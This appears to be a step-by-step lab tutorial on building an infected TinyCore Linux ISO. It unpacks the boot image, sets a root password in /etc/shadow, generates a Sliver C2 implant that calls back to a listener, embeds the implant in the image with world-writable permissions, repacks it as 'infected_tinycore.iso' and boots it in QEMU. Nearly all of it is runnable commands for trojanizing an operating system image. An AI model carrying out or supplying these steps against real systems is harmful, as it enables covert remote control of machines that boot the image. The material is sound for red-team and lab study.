## Step 1 - Prepare
**Download Tinycore Core** - http://www.tinycorelinux.net/downloads.html  
  
**Download Qemu** - https://qemu.weilnetz.de/w64/2025/
  
**Kali VM** with makeisofs. Run the command below to get the makeisofs command:  
`sudo apt install genisoimage`  
  
If you face issues with apt install with Kali, refer to the links below:  
1. https://benleeyr.wordpress.com/2025/08/11/kali-error-missing-key-827/
2. https://benleeyr.wordpress.com/2023/12/12/kali-unable-to-locate-package/

## Step 2 - Unpack
1. In Kali, open Core-current.iso with Engrampa Archive Manager > navigate into boot folder
2. Copy core.gz into Desktop
3. Launch Terminal in Kali and run the commands below  
 `cd Desktop`  
 `mkdir corefs`  
 `cd corefs`  
 `gzip -dc ../core.gz | sudo cpio -idm --no-absolute-filenames && rm -f ../core.gz`

This unpacks the VM OS files into ~/Desktop/corefs

## Step 3 - Modify
1. You may choose to modify /etc/shadow to input a password for root, as TinyCore doesn't have a password for root  
 `cd ~/Desktop/corefs/etc`  
 `sudo nano shadow`  
 Input `root:$1$df1h96V7$YerCPpgXn6D1SK/vgZAtn1:20307:0:99999:7:::` for default root password as of root

2. Generate a Sliver C2 payload and embed into TinyCore's /root folder  
 `sudo systemctl sliver start`  
 `sliver`  
 `generate --os linux --arch 386 --format elf --http <listener IP or URL> --save output.elf`
 `exit`  
 `sudo cp output.elf ~/Desktop/corefs/root`  
 `sudo chmod 777 ~/Desktop/corefs/root/output.elf`

## Step 4 - Repack
1. Repack with commands below to create an infected core.gz on ~/Desktop:  
 `cd ~/Desktop/corefs`  
 `find . -print | sudo cpio -o -H newc -R root:root > ../core.cpio`  
 `gzip ../core.cpio`  
 `mv ../core.cpio.gz ../core.gz`  

2. Create a temporary folder to hold new content + old bootloaders:  
 `cd ~/Desktop`  
 `mkdir tempo`  

3. Open Core-current.iso with Engrampa Archive Manager > copy both boot and [BOOT] folders into Kali ~/Desktop/tempo

4. Run the commands to replace the clean core.gz, with infected core.gz, then package into ISO:  
 `cd ~/Desktop/tempo/boot`  
 `rm -f core.gz`  
 `cp ~/Desktop/core.gz ~/Desktop/tempo/boot`  
 `cd ~/Desktop`  
 `mkisofs -o infected_tinycore.iso -R -J -V "TINYCORE" -no-emul-boot -boot-load-size 4 -boot-info-table -b boot/isolinux/isolinux.bin -c boot/isolinux/boot.cat ~/Desktop/tempo`  

## Step 5 - Run
Copy out infected_tinycore.iso to Windows, then run with qemu  
`qemu-system-x86_64.exe -boot d -cdrom infected_tinycore.iso -m 1024`

## Notes on installing curl + openssl on TinyVM
1. Download below and place on Kali Desktop:  
`cd ~/Desktop`  
`wget http://tinycorelinux.net/16.x/x86/tcz/gcc_libs.tcz`  
`wget http://tinycorelinux.net/16.x/x86/tcz/libzstd.tcz`  
`wget http://tinycorelinux.net/16.x/x86/tcz/openssl.tcz`  
`wget http://tinycorelinux.net/16.x/x86/tcz/ca-certificates.tcz`  
`wget http://tinycorelinux.net/16.x/x86/tcz/curl.tcz`  

2. Follow steps above to pack in up to Step 3. Place the .tcz files in the VM's /home with commands below:  
`cd ~/Desktop/corefs/home`  
`sudo cp ~/Desktop/gcc_libs.tcz .`  
`sudo cp ~/Desktop/libzstd.tcz .`  
`sudo cp ~/Desktop/openssl.tcz .`  
`sudo cp ~/Desktop/ca-certificates.tcz .`  
`sudo cp ~/Desktop/curl.tcz .`  
`sudo chmod 777 *`  

3. Then continue repackaging and running.

4. Install using the commands and sequence below. Do not sudo, do not install as root:  
`cd /home`  
`tce-load -i gcc_libs.tcz`  
`tce-load -i libzstd.tcz`  
`tce-load -i openssl.tcz`  
`tce-load -i ca-certificates.tcz`  
`tce-load -i curl.tcz`  